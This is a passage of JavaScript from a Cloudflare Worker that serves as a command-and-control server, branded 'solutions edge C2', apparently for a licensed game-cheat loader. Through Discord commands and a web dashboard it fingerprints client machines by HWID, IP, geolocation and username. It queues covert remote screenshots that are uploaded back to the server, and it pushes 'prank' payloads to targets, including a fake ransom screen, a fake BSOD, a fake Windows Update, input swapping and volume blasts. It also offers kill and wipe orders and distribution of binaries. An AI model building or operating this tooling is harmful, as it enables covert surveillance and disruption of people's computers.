    return discordEmbedResp("Remote Config Updated", 5763719, `Config override for HWID \`${target}\`:\n${cfgDisplay}\n\nApplied on next heartbeat.`);
  }

  if (name === "timeline") {
    const raw = getOpt(opts, "query");
    const target = resolveHwidTarget(raw, c2State, sessions);
    if (!target) return discordEmbedResp("Error", 15158332, "Could not resolve target.");
    const events = await getTimeline(env.SLTN_KV, target);
    if (!events.length) return discordEmbedResp("Timeline Empty", 5793266, `No events recorded for HWID \`${target}\`.`);
    const lines = events.slice(-25).map((e) => {
      const d = new Date(e.ts * 1000).toISOString().replace("T", " ").slice(0, 19);
      const detail = e.type === "msg" ? `msg: "${(e.text || "").slice(0, 60)}"` : e.type === "rcfg" ? `rcfg: ${e.key}=${e.value}` : e.type === "ban" ? `banned${e.reason ? ": " + e.reason : ""}` : e.type === "unban" ? "unbanned" : e.type === "spoof" ? `spoof detected: ${e.reason || "?"}` : e.type === "checkin" ? `checkin from ${e.ip || "?"}` : e.type === "kill" ? "kill ordered" : e.type === "shutdown" ? "shutdown ordered" : JSON.stringify(e).slice(0, 80);
      return `\`${d}\` ${detail}`;
    });
    return discordEmbedResp(`Timeline — ${target.slice(0, 16)}...`, 5793266, lines.join("\n"));
  }

  if (name === "hwinfo") {
    const raw = getOpt(opts, "query");
    const target = resolveHwidTarget(raw, c2State, sessions);
    const sess = sessions.find((s) => s.hwid === target || matchSessionToken(s, raw));
    if (!sess) return discordEmbedResp("Not Found", 15158332, `No session found for \`${raw}\`.`);
    const hw = sess.hw_info || {};
    const fields = [
      { name: "HWID", value: `\`${sess.hwid || "-"}\``, inline: true },
      { name: "Anchor", value: `\`${sess.anchor || "-"}\``, inline: true },
      { name: "HW Fingerprint", value: `\`${sess.hw_fp || "-"}\``, inline: true },
      { name: "CPU", value: `\`${hw.cpu || "Not reported"}\``, inline: false },
      { name: "GPU", value: `\`${hw.gpu || "Not reported"}\``, inline: false },
      { name: "RAM", value: hw.ram_mb ? `\`${hw.ram_mb} MB (${Math.round(hw.ram_mb / 1024)} GB)\`` : "`Not reported`", inline: true },
      { name: "Disk", value: `\`${hw.disk || "Not reported"}\``, inline: true },
      { name: "OS", value: `\`${hw.os || "Not reported"}\``, inline: true },
      { name: "User@PC", value: `\`${sess.user || "?"}@${sess.pc || "?"}\``, inline: true },
      { name: "IP / Geo", value: `\`${sess.ip || "?"}\` ${sess.geo || ""}`, inline: true },
      { name: "ISP / ASN", value: `\`${sess.isp || "?"}\``, inline: true },
    ];
    return jsonResp({ type: 4, data: { embeds: [{ title: `Hardware Info — ${(sess.hwid || "?").slice(0, 16)}...`, color: 5793266, fields, footer: { text: "solutions edge C2" }, timestamp: new Date().toISOString() }] } });
  }

  if (name === "geomap") {
    const filter = getOpt(opts, "filter") || "all";
    const filtered = sessions.filter((s) => {
      if (filter === "online") return now - (s.last_seen || 0) <= 30 && !s.revoked && !s.kill_ordered;
      if (filter === "vpn") return s.vpn_flag;
      if (filter === "banned") return s.revoked || s.kill_ordered;
      return true;
    });
    const geoCount = {};
    for (const s of filtered) {
      const g = s.geo || "Unknown";
      const country = g.split(" / ")[0] || "Unknown";
      geoCount[country] = (geoCount[country] || 0) + 1;
    }
    const sorted = Object.entries(geoCount).sort((a, b) => b[1] - a[1]);
    const lines = sorted.slice(0, 25).map(([country, cnt]) => `:flag_${country.toLowerCase().slice(0, 2)}: **${country}** — ${cnt} session${cnt > 1 ? "s" : ""}`);
    const ipCount = {};
    for (const s of filtered) {
      if (s.ip) ipCount[s.ip] = (ipCount[s.ip] || 0) + 1;
    }
    const topIps = Object.entries(ipCount).sort((a, b) => b[1] - a[1]).slice(0, 10).map(([ip, cnt]) => `\`${ip}\` × ${cnt}`);
    const desc = `**${filtered.length}** sessions (filter: ${filter})\n\n**By Country:**\n${lines.join("\n") || "(none)"}\n\n**Top IPs:**\n${topIps.join("\n") || "(none)"}`;
    return discordEmbedResp(`Geo Distribution — ${filter}`, 5793266, desc);
  }

  if (name === "alerts") {
    const setting = getOpt(opts, "setting");
    const mode = getOpt(opts, "mode");
    if (!c2State.alerts) c2State.alerts = { alert_ban_evasion: true, alert_new_machine: true, alert_key_share: true, alert_ip_change: false };
    if (!setting || setting === "status") {
      const lines = Object.entries(c2State.alerts).map(([k, v]) => `${v ? "✅" : "❌"} **${k.replace("alert_", "").replace(/_/g, " ")}** — ${v ? "ON" : "OFF"}`);
      return discordEmbedResp("Webhook Alert Config", 5793266, lines.join("\n"));
    }
    if (setting && mode && c2State.alerts.hasOwnProperty(setting)) {
      c2State.alerts[setting] = mode === "on";
      await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin alerts ${setting}=${mode}`)]);
      return discordEmbedResp("Alert Updated", 5763719, `**${setting.replace("alert_", "").replace(/_/g, " ")}** set to **${mode.toUpperCase()}**.`);
    }
    return discordEmbedResp("Error", 15158332, "Invalid setting or missing mode.");
  }

  
  if (name === "screenshot") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Not Found", 15158332, "No session matched that HWID / Discord ID / user@pc.");
    const maxw = Math.min(1920, Math.max(320, parseInt(getOpt(opts, "width") || "960", 10) || 960));
    const qual = Math.min(90, Math.max(30, parseInt(getOpt(opts, "quality") || "65", 10) || 65));
    if (!c2State.screen_req) c2State.screen_req = {};
    const shotId = crypto.randomUUID().slice(0, 12);
    c2State.screen_req[target] = { id: shotId, at: Math.floor(Date.now() / 1000), max_w: maxw, q: qual };
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `screenshot ${shotId} -> ${target}`)]);
    const origin = new URL(request.url).origin;
    return discordEmbedResp("Screen Capture Queued", 5763719, `Request \`${shotId}\` queued for \`${target}\` at ${maxw}px q${qual}.\nOpen ${origin}/screen?hwid=${encodeURIComponent(target)} — it lands on the next heartbeat and stays for an hour.`);
  }
  if (name === "pranklist") {
    const rows = [
      "**Screen** - `ransom` ransom panel / `bsod` stop-code screen / `update` fake Windows Update / `popups` popup storm",
      "**Control** - `full` everything at once / `chain` sequenced doses",
      "**Input** - `keys` swap A/D/W/S + arrows / `volume` max-out blast / `siren` synth tone loop",
      "**System** - `flip` rotate display 180 / `wallpaper` replace desktop / `eject` open optical tray",
      "`stop` cancels anything running. `/prankstop` cancels everything, everywhere.",
      "All of them restore themselves when the timer ends; hold **ESC 3s** on the target to abort early."
    ];
    return discordEmbedResp("Prank Catalogue", 5763719, rows.join("\n"));
  }
  if (name === "prankstop") {
    const queued = Object.keys(c2State.prank_hwids || {}).length;
    c2State.prank_hwids = {};
    c2State.prank_queue = {};
    c2State.prank_stop_ts = Math.floor(Date.now() / 1000);
    c2State.prank_stop_sent = {};
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin prankstop (${queued} queued cleared)`)]);
    return discordEmbedResp("Prank Stop Broadcast", 15158332, `Cleared **${queued}** queued prank(s). Every session receives \`pv|stop|0\` on its next heartbeat.`);
  }
  if (name === "prankat") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Not Found", 15158332, "No session matched that HWID / Discord ID / user@pc.");
    const mode = String(getOpt(opts, "mode") || "full").toLowerCase();
    const delay = Math.min(86400, Math.max(5, parseInt(getOpt(opts, "delay") || "60", 10) || 60));
    const secs = Math.min(300, Math.max(5, parseInt(getOpt(opts, "seconds") || "45", 10) || 45));
    const payload = mode === "stop" ? "pv|stop|0" : `pv|${mode}|${secs}`;
    if (!c2State.prank_queue) c2State.prank_queue = {};
    if (!c2State.prank_queue[target]) c2State.prank_queue[target] = [];
    c2State.prank_queue[target].push({ at: Math.floor(Date.now() / 1000) + delay, payload });
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin prankat ${payload} -> ${target} in ${delay}s`)]);
    return discordEmbedResp("Prank Scheduled", 5763719, `**${mode}** fires in **${delay}s** (runtime ${secs}s) on HWID \`${target}\`. Queued: ${c2State.prank_queue[target].length}.`);
  }
  if (name === "prankvirus") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Not Found", 15158332, "No session matched that HWID / Discord ID / user@pc.");
    const mode = String(getOpt(opts, "mode") || "full").toLowerCase();
    const validModes = ["ransom", "bsod", "popups", "full", "update", "flip", "keys", "volume", "wallpaper", "eject", "siren", "stop"];
    if (!validModes.includes(mode)) return discordEmbedResp("Error", 15158332, `Invalid mode. Choose: ${validModes.join(", ")}`);
    const secs = Math.min(300, Math.max(5, parseInt(getOpt(opts, "seconds") || "45", 10) || 45));
    if (!c2State.prank_hwids) c2State.prank_hwids = {};
    const payload = mode === "stop" ? "pv|stop|0" : `pv|${mode}|${secs}`;
    c2State.prank_hwids[target] = payload;
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin prankvirus ${payload} -> ${target}`)]);
    const desc = mode === "stop" ? "**Cancel signal**" : `**${mode}** for **${secs}s**`;
    return discordEmbedResp("Prank Virus Queued", 16753920, `${desc} queued for HWID \`${target}\`. Fires on next heartbeat.`);
  }
  if (name === "prank") {
    const target = resolveHwidTarget(getOpt(opts, "hwid"), c2State, sessions);
    if (!target) return discordEmbedResp("Error", 15158332, "Missing target.");
    const action = getOpt(opts, "action");
    const validPranks = ["monitor_off", "swap_mouse", "fake_virus", "prank_virus", "beep_spam", "hide_taskbar"];
    if (!validPranks.includes(action)) return discordEmbedResp("Error", 15158332, `Invalid prank action. Choose: ${validPranks.join(", ")}`);
    if (!c2State.prank_hwids) c2State.prank_hwids = {};
    c2State.prank_hwids[target] = action;
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `admin prank ${action} -> ${target}`)]);
    const labels = { monitor_off: "Monitor Off", swap_mouse: "Swap Mouse Buttons", fake_virus: "Fake Virus (spam popups + beeps)", prank_virus: "Prank Virus (full takeover)", beep_spam: "Beep Spam", hide_taskbar: "Hide Taskbar" };
    return discordEmbedResp("Prank Queued", 16753920, `**${labels[action] || action}** queued for HWID \`${target}\`. Fires on next heartbeat.`);
  }

  return discordEmbedResp("Unknown Command", 15158332, "Unrecognized slash command.");
}

/* ---- Dashboard HTML UI ---- */
const SCREEN_VIEWER_HTML = `<!doctype html>
<meta charset="utf-8"><title>screen</title>
<style>
 body{background:#0b0c0e;color:#d8dbe0;font:13px/1.4 Consolas,monospace;margin:0;padding:18px}
 input,button{background:#15171b;color:#d8dbe0;border:1px solid #2b2f36;padding:7px 9px;font:inherit}
 button{cursor:pointer} #s{color:#6b7280;margin:10px 0} img{max-width:100%;border:1px solid #2b2f36;display:none}
</style>
<input id="h" placeholder="hwid / user@pc" size="46"><button onclick="req()">request</button><label style="margin-left:12px"><input type="checkbox" id="live" checked> live</label>
<div id="s">idle</div><img id="i">
<script>
let hwid = "", last = "";
const preset = new URLSearchParams(location.search).get("hwid");
if (preset) { document.getElementById("h").value = preset; req(); }
async function req() {
  hwid = document.getElementById("h").value.trim();
  if (!hwid) return;
  const r = await fetch("/api/screen/request", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ hwid }) });
  const j = await r.json();
  document.getElementById("s").textContent = j.ok ? "queued " + j.id + " - waiting for heartbeat" : "error: " + (j.error || r.status);
}
async function poll() {
  if (!hwid) return;
  const r = await fetch("/api/screen/meta?hwid=" + encodeURIComponent(hwid));
  const m = await r.json();
  if (m.ok && m.id !== last) {
    last = m.id;
    const img = document.getElementById("i");
    img.style.display = "block";
    img.src = "/api/screen/latest?hwid=" + encodeURIComponent(hwid) + "&t=" + Date.now();
    document.getElementById("s").textContent = "shot " + m.id + " at " + new Date(m.at * 1000).toLocaleTimeString() + " - " + m.kb + " KB";
    if (document.getElementById("live").checked) req();
  }
}
setInterval(poll, 2000);
</script>`;

const DASHBOARD_HTML = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>solutions // Cloudflare C2</title>
<style>
:root{--bg:#09090b;--card:#111115;--bdr:#27272a;--red:#ef4444;--red2:#dc2626;--txt:#f4f4f5;--mut:#a1a1aa;--ok:#22c55e;--warn:#f59e0b;}
*{box-sizing:border-box;font-family:Inter,system-ui,-apple-system,Segoe UI,sans-serif}
body{margin:0;background:radial-gradient(circle at top right,#260b0f 0%,var(--bg) 42%);color:var(--txt);min-height:100vh}
.wrap{max-width:1460px;margin:0 auto;padding:22px}
.hdr{display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid var(--bdr);padding-bottom:14px;margin-bottom:20px;gap:12px;flex-wrap:wrap}
.brand{display:flex;align-items:center;gap:10px;font-weight:800;font-size:20px;letter-spacing:.5px}
.dot{width:10px;height:10px;border-radius:50%;background:var(--red);box-shadow:0 0 12px var(--red)}
.pill{font-size:11px;padding:3px 9px;border-radius:999px;background:#1e1b2e;border:1px solid #3f3f46;color:#e4e4e7}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(320px,1fr));gap:16px;margin-bottom:18px}
.card{background:var(--card);border:1px solid var(--bdr);border-radius:10px;padding:16px}
.card h3{margin:0 0 12px 0;font-size:14px;text-transform:uppercase;letter-spacing:.8px;color:var(--mut)}
input,select,button{background:#18181b;border:1px solid #3f3f46;color:var(--txt);border-radius:7px;padding:8px 11px;font-size:13px;outline:none}
input:focus,select:focus{border-color:var(--red)}
button{cursor:pointer;font-weight:600;transition:.15s}
button.pri{background:var(--red2);border-color:var(--red);color:#fff}
button.pri:hover{background:var(--red)}
button.sm{padding:4px 8px;font-size:11px}
table{width:100%;border-collapse:collapse;font-size:12.5px}
th,td{text-align:left;padding:9px 8px;border-bottom:1px solid #202026;vertical-align:middle}
th{color:var(--mut);font-weight:600;font-size:11px;text-transform:uppercase}
.badge{padding:2px 7px;border-radius:6px;font-size:11px;font-weight:700;display:inline-block}
.b-ok{background:#052e16;color:#4ade80;border:1px solid #166534}
.b-ban{background:#450a0a;color:#fca5a5;border:1px solid #991b1b}
.b-warn{background:#422006;color:#fcd34d;border:1px solid #854d0e}
.b-off{background:#18181b;color:#a1a1aa;border:1px solid #27272a}
.row{display:flex;gap:8px;flex-wrap:wrap;align-items:center}
.mono{font-family:ui-monospace,Consolas,monospace;font-size:12px}
#logs{max-height:240px;overflow-y:auto;background:#09090d;border:1px solid var(--bdr);border-radius:8px;padding:10px;font-family:ui-monospace,Consolas,monospace;font-size:11.5px;line-height:1.5}
.login-box{max-width:380px;margin:110px auto;padding:24px;background:var(--card);border:1px solid var(--bdr);border-radius:12px}
</style></head><body>
<div id="loginView" class="login-box" style="display:none">
  <div class="brand" style="margin-bottom:14px"><span class="dot"></span>solutions<span class="pill">Cloudflare Edge</span></div>
  <div class="row" style="flex-direction:column;align-items:stretch">
    <input id="pw" type="password" placeholder="Admin Password" onkeydown="if(event.key==='Enter')doLogin()">
    <button class="pri" onclick="doLogin()">Sign In</button>
    <div id="loginErr" style="color:#f87171;font-size:12px"></div>
  </div>
</div>

<div id="dashView" class="wrap" style="display:none">
  <div class="hdr">
    <div class="brand"><span class="dot"></span>solutions <span class="pill">Cloudflare Edge C2</span> <span id="statsPill" class="pill">Loading...</span></div>
    <div class="row">
      <button id="lkBtn" onclick="toggleLockdown()">Lockdown: OFF</button>
      <button onclick="regDiscord()">Sync Discord Slash Commands</button>
      <button onclick="testDiscord()">Test Discord Alert</button>
      <button onclick="clearDead()">Clear Offline</button>
      <button onclick="doLogout()">Logout</button>
    </div>
  </div>

  <div class="grid">
    <div class="card">
      <h3>Keyserver Mint (Edge KV Vault)</h3>
      <div class="row" style="margin-bottom:10px">
        <select id="gk_plan">
          <option value="1h">1 Hour</option><option value="1d">1 Day</option><option value="7d" selected>7 Days</option>
          <option value="30d">30 Days</option><option value="90d">90 Days</option><option value="365d">365 Days</option><option value="lifetime">Lifetime</option>
        </select>
        <input id="gk_label" placeholder="Customer / Label" style="flex:1;min-width:120px">
      </div>
      <div class="row" style="margin-bottom:10px">
        <input id="gk_hwid" placeholder="Optional 64-hex HWID lock" style="flex:1">
        <button class="pri" onclick="genKey()">Generate Key</button>
      </div>
      <div id="gk_out" class="mono" style="color:#4ade80;word-break:break-all"></div>
    </div>

    <div class="card">
      <h3>MOTD Banner & Key Revocation</h3>
      <div class="row" style="margin-bottom:10px">
        <input id="motd_inp" placeholder="Loader MOTD notice..." style="flex:1">
        <button onclick="setMotd()">Save MOTD</button>
      </div>
      <div class="row">
        <input id="rk_inp" placeholder="Key tag (SLTN-XXXX)" style="flex:1">
        <button class="sm" onclick="revKey(true)">Revoke Key</button>
        <button class="sm" onclick="revKey(false)">Restore Key</button>
      </div>
      <div id="rk_list" class="mono" style="margin-top:8px;color:var(--mut)"></div>
    </div>
  </div>

  <div class="card" style="margin-bottom:18px;overflow-x:auto">
    <div class="row" style="justify-content:space-between;margin-bottom:10px">
      <h3 style="margin:0">Live & Recent Client Sessions</h3>
      <input id="filterInp" placeholder="Search Discord / User / HWID / IP / Key..." oninput="drawRows()" style="width:280px">
    </div>
    <table>
      <thead><tr><th>User@PC</th><th>Discord</th><th>IP / Geo</th><th>Ver</th><th>Key / Label</th><th>Status</th><th>Game</th><th>HWID / Anchor</th><th>Guard</th><th>Seen</th><th>Actions</th></tr></thead>
      <tbody id="sessBody"></tbody>
    </table>
  </div>

  <div class="card">
    <h3>Edge Activity Log</h3>
    <div id="logs"></div>
  </div>
</div>

<script>
let curData = { sessions: [], now: 0, lockdown: false };
async function api(url, body){
  const r = await fetch(url, body ? {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)} : {});
  if (r.status === 401) { showLogin(); throw new Error('401'); }
  return r.json();
}
function showLogin(){ loginView.style.display='block'; dashView.style.display='none'; }
function showDash(){ loginView.style.display='none'; dashView.style.display='block'; refresh(); }
async function doLogin(){
  const r = await fetch('/api/login',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({password:pw.value})});
  if(r.ok){ loginErr.textContent=''; showDash(); } else { const d=await r.json().catch(()=>({})); loginErr.textContent=d.error||'Invalid password'; }
}
async function doLogout(){ await fetch('/api/logout',{method:'POST'}); showLogin(); }
async function genKey(){
  gk_out.textContent='Minting PBKDF2-150k slot...';
  const r = await api('/api/genkey',{plan:gk_plan.value,label:gk_label.value,hwid:gk_hwid.value});
  gk_out.style.color = r.error ? '#f87171' : '#4ade80';
  gk_out.textContent = r.error || ('MINTED: ' + r.key + ' (synced to KV Vault)');
  refresh();
}
async function setMotd(){ await api('/api/motd',{motd:motd_inp.value}); refresh(); }
async function toggleLockdown(){ await api('/api/lockdown',{enabled:!curData.lockdown}); refresh(); }
async function revKey(rev){ if(!rk_inp.value) return; await api(rev?'/api/revoke_key':'/api/unrevoke_key',{key_tag:rk_inp.value}); rk_inp.value=''; refresh(); }
async function banHwid(hwid, rev){ await api(rev?'/api/revoke':'/api/unrevoke',{hwid}); refresh(); }
async function banDc(dc){ await api('/api/ban_dc',{dc}); refresh(); }
async function wipeHwid(hwid){ await api('/api/wipe',{hwid}); refresh(); }
async function killHwid(hwid){ await api('/api/kill',{hwid}); refresh(); }
async function kickSess(id){ await api('/api/kick',{id}); refresh(); }
async function clearDead(){ await api('/api/clear_dead',{}); refresh(); }
async function testDiscord(){ const r=await api('/api/discord_test',{}); alert(r.ok?'Discord test sent!':'Webhook not configured or failed'); }
async function regDiscord(){ const r=await api('/api/discord/register',{}); alert(r.ok?'Slash commands synced with Discord!':'Failed: '+(r.error||r.status)); }

function drawRows(){
  const esc = (x) => String(x||'').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/"/g,'&quot;');
  const q = (filterInp.value || '').trim().toLowerCase();
  const now = curData.now || Math.floor(Date.now()/1000);
  const list = (curData.sessions || []).slice().reverse().filter(s => {
    if (!q) return true;
    return [s.user,s.pc,s.dc_user,s.dc_id,s.ip,s.key_tag,s.label,s.hwid,s.anchor,s.hw_fp].some(v => String(v||'').toLowerCase().includes(q));
  });
  sessBody.innerHTML = list.map(s => {
    const age = Math.max(0, now - (s.last_seen||now));
    const badge = s.kill_ordered ? '<span class="badge b-ban">KILLED</span>'
      : s.revoked ? '<span class="badge b-ban">BANNED</span>'
      : age <= 60 ? '<span class="badge b-ok">ONLINE</span>'
      : '<span class="badge b-off">OFFLINE</span>';
    const spBadge = s.spoof_count > 0 ? '<br><span class="badge b-ban" title="'+esc(s.spoof_reason)+'">SPOOF x'+s.spoof_count+'</span>' : '';
    const dcHtml = s.dc_id ? '<b>@'+esc(s.dc_user||'-')+'</b><br><span class="mono" style="color:var(--mut)">'+esc(s.dc_id)+'</span>' : (s.dc_user ? '@'+esc(s.dc_user) : '<span style="color:var(--mut)">-</span>');
    const gTxt = 'V' + (s.guard_tier||0) + ' 0x' + (s.guard_flags||0).toString(16).toUpperCase();
    return '<tr>' +
      '<td><b>'+esc(s.user||'?')+'</b>@'+esc(s.pc||'?')+'<br>'+badge+spBadge+'</td>' +
      '<td>'+dcHtml+'</td>' +
      '<td class="mono">'+esc(s.ip||'-')+'<br><span style="color:var(--mut)">'+esc(s.geo||'')+'</span></td>' +
      '<td class="mono">'+esc(s.loader_ver||'-')+'</td>' +
      '<td><span class="mono">'+esc(s.key_tag||'-')+'</span><br><span style="color:var(--mut)">'+esc(s.label||'')+'</span></td>' +
      '<td>'+esc(s.status||'-')+'</td>' +
      '<td>'+esc(s.game_state||'-')+(s.players?' ('+s.players+'p)':'')+'</td>' +
      '<td class="mono" title="'+esc(s.hwid)+' / '+esc(s.anchor)+'">'+esc((s.hwid||'-').slice(0,14))+'<br><span style="color:var(--mut)">'+esc((s.anchor||'').slice(0,10))+'</span></td>' +
      '<td class="mono">'+gTxt+'</td>' +
      '<td>'+age+'s</td>' +
      '<td class="row">' +
        (s.hwid ? (s.revoked ? '<button class="sm" onclick="banHwid(\\''+esc(s.hwid)+'\\',false)">Unban</button>' : '<button class="sm" onclick="banHwid(\\''+esc(s.hwid)+'\\',true)">Ban</button>') : '') +
        (s.dc_id ? '<button class="sm" onclick="banDc(\\''+esc(s.dc_id)+'\\')">BanDC</button>' : '') +
        (s.hwid ? '<button class="sm pri" onclick="wipeHwid(\\''+esc(s.hwid)+'\\')">Wipe</button>' : '') +
        '<button class="sm" onclick="kickSess(\\''+esc(s.id)+'\\')">Del</button>' +
      '</td></tr>';
  }).join('');
}

async function refresh(){
  try {
    const [sd, lg, rk] = await Promise.all([api('/api/sessions'), api('/api/log'), api('/api/revoked_keys')]);
    curData = sd;
    const now = sd.now || Math.floor(Date.now()/1000);
    if (sd.motd !== undefined && document.activeElement !== motd_inp) motd_inp.value = sd.motd || '';
    lkBtn.textContent = sd.lockdown ? 'Lockdown: ON' : 'Lockdown: OFF';
    lkBtn.className = sd.lockdown ? 'pri' : '';
    const active = (sd.sessions||[]).filter(s => (now - s.last_seen) <= 60 && !s.revoked && !s.kill_ordered).length;
    statsPill.textContent = active + ' online / ' + (sd.sessions||[]).length + ' total';
    drawRows();
    rk_list.textContent = 'Revoked Keys: ' + ((rk.keys||[]).join(', ') || 'None');
    logs.innerHTML = (lg.entries||[]).slice().reverse().map(e => '<div><span style="color:var(--mut)">['+new Date(e.ts*1000).toLocaleTimeString()+']</span> '+e.text.replace(/</g,'&lt;')+'</div>').join('');
  } catch(e){}
}

(async()=>{
  try { await api('/api/sessions'); showDash(); setInterval(refresh, 5000); } catch { showLogin(); }
})();
</script></body></html>`;

function jsonResp(obj, status = 200, extraHeaders = {}) {
  return new Response(JSON.stringify(obj), {
    status,
    headers: { "Content-Type": "application/json", ...extraHeaders },
  });
}

/* ---- Main Worker Router ---- */
export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method;

    if (method === "POST" && path === "/interactions") return handleDiscordInteraction(request, env);
    if (method === "POST" && path === "/api/checkin") return handleCheckin(request, env, ctx);
    if (method === "POST" && path === "/api/heartbeat") return handleHeartbeat(request, env, ctx);
    if (method === "POST" && path === "/api/slot") return handleSlotLookup(request, env);
    if (method === "GET" && path === "/api/version") return handleVersionProxy(env);
    if (method === "GET" && path.startsWith("/api/download/")) return handleDownloadProxy(env, path.slice("/api/download/".length));

    if (method === "POST" && path === "/api/login") {
      const body = await request.json().catch(() => ({}));
      const expected = String(env.ADMIN_PASSWORD || "").trim();
      if (!expected) return jsonResp({ ok: false, error: "ADMIN_PASSWORD secret is not configured on this Worker" }, 503);
      if (String(body.password || "").trim() !== expected) return jsonResp({ ok: false, error: "Invalid password" }, 401);
      const tok = await signAuthCookie(env.SESSION_SECRET || expected);
      const secFlag = url.protocol === "https:" ? "; Secure" : "";
      return jsonResp({ ok: true }, 200, { "Set-Cookie": `sltn_cf_sess=${tok}; HttpOnly${secFlag}; SameSite=Lax; Path=/; Max-Age=86400` });
    }
    if (method === "POST" && path === "/api/logout") {
      return jsonResp({ ok: true }, 200, { "Set-Cookie": "sltn_cf_sess=; HttpOnly; Secure; Path=/; Max-Age=0" });
    }
    
  if (method === "GET" && path === "/screen") {
    return new Response(SCREEN_VIEWER_HTML, { headers: { "Content-Type": "text/html; charset=utf-8" } });
  }
  if (method === "POST" && path === "/api/screen/request") {
    if (!(await verifyAuthCookie(request, env))) return jsonResp({ error: "auth" }, 401);
    const body = await request.json().catch(() => ({}));
    const hwid = String(body.hwid || "").trim();
    if (!hwid) return jsonResp({ error: "hwid required" }, 400);
    const c2State = await loadC2State(env.SLTN_KV);
    if (!c2State.screen_req) c2State.screen_req = {};
    c2State.screen_req[hwid] = {
      id: crypto.randomUUID().slice(0, 12),
      at: Math.floor(Date.now() / 1000),
      max_w: Math.min(1920, Math.max(320, Number(body.max_w) || 960)),
      q: Math.min(90, Math.max(30, Number(body.q) || 65))
    };
    await Promise.all([saveC2State(env.SLTN_KV, c2State), appendLog(env.SLTN_KV, `screen request -> ${hwid.slice(0, 16)}`)]);
    return jsonResp({ ok: true, id: c2State.screen_req[hwid].id });
  }
  if (method === "POST" && path === "/api/screen/upload") {
    const url = new URL(request.url);
    const hwid = String(url.searchParams.get("hwid") || "");
    const id = String(url.searchParams.get("id") || "");
    const ts = Number(url.searchParams.get("ts") || 0);
    const now = Math.floor(Date.now() / 1000);
    if (!hwid || !id || Math.abs(now - ts) > 120) return jsonResp({ ok: false, error: "stale" }, 400);
    const c2State = await loadC2State(env.SLTN_KV);
    let ownerKey = "";
    for (const [k, v] of Object.entries(c2State.screen_req || {})) {
      if (v && v.id === id) { ownerKey = k; break; }
    }
    if (!ownerKey) return jsonResp({ ok: false, error: "no request" }, 409);
    const bytes = await request.arrayBuffer();
    if (!bytes || bytes.byteLength < 256) return jsonResp({ ok: false, error: "empty" }, 400);
    delete c2State.screen_req[ownerKey];
    await Promise.all([
      saveC2State(env.SLTN_KV, c2State),
      env.SLTN_KV.put(`shot:${ownerKey}:${id}`, bytes, { expirationTtl: 3600 }),
      env.SLTN_KV.put(`shot:${ownerKey}:latest`, JSON.stringify({ id, at: ts, kb: Math.round(bytes.byteLength / 1024) }), { expirationTtl: 3600 }),
      appendLog(env.SLTN_KV, `screen ${id} <- ${ownerKey.slice(0, 16)} (${Math.round(bytes.byteLength / 1024)} KB)`)
    ]);
    return jsonResp({ ok: true });
  }
  if (method === "GET" && path === "/api/screen/latest") {
    if (!(await verifyAuthCookie(request, env))) return jsonResp({ error: "auth" }, 401);
    const hwid = new URL(request.url).searchParams.get("hwid") || "";
    const meta = await env.SLTN_KV.get(`shot:${hwid}:latest`, "json");
    if (!meta) return jsonResp({ ok: false, error: "no shot" });
    const bytes = await env.SLTN_KV.get(`shot:${hwid}:${meta.id}`, "arrayBuffer");
    if (!bytes) return jsonResp({ ok: false, error: "expired" });
    return new Response(bytes, {
      headers: { "Content-Type": "image/jpeg", "Cache-Control": "no-store", "X-Shot-Id": meta.id, "X-Shot-At": String(meta.at) }
    });
  }
  if (method === "GET" && path === "/api/screen/meta") {
    if (!(await verifyAuthCookie(request, env))) return jsonResp({ error: "auth" }, 401);
    const hwid = new URL(request.url).searchParams.get("hwid") || "";
    const meta = await env.SLTN_KV.get(`shot:${hwid}:latest`, "json");
    return jsonResp(meta ? { ok: true, hwid, ...meta } : { ok: false });
  }
  if (method === "GET" && (path === "/" || path === "/index.html")) {
      return new Response(DASHBOARD_HTML, { headers: { "Content-Type": "text/html; charset=utf-8" } });
    }

    const expectedAdmin = String(env.ADMIN_PASSWORD || "").trim();
    const bearerTok = (request.headers.get("Authorization") || "").replace(/^Bearer\s+/i, "").trim();
    const authedAdmin = (expectedAdmin && bearerTok && bearerTok === expectedAdmin) || (await verifyAuthCookie(request, env));
    if (!authedAdmin) return jsonResp({ error: "Unauthorized" }, 401);

    if (method === "POST" && path === "/api/admin/publish_manifest") {
      const txt = await request.text();
      if (!txt || txt.length > 65536) return jsonResp({ ok: false, error: "Invalid manifest" }, 400);
      await Promise.all([
        env.SLTN_KV.put("rel:version", txt),
        appendLog(env.SLTN_KV, "admin published signed release manifest to KV"),
      ]);
      return jsonResp({ ok: true });
    }
    if ((method === "PUT" || method === "POST") && path.startsWith("/api/admin/publish_file/")) {
      const fname = decodeURIComponent(path.slice("/api/admin/publish_file/".length));
      if (!fname || fname.includes("..") || fname.includes("/") || fname.includes("\\")) {
        return jsonResp({ ok: false, error: "Invalid filename" }, 400);
      }
      const bytes = await request.arrayBuffer();
      if (!bytes || bytes.byteLength === 0 || bytes.byteLength > 24 * 1024 * 1024) {
        return jsonResp({ ok: false, error: "Invalid binary size (must be 1B..24MB)" }, 400);
      }
      await Promise.all([
        env.SLTN_KV.put(`rel:file:${fname}`, bytes),
        appendLog(env.SLTN_KV, `admin published ${fname} (${bytes.byteLength} bytes) to KV`),
      ]);
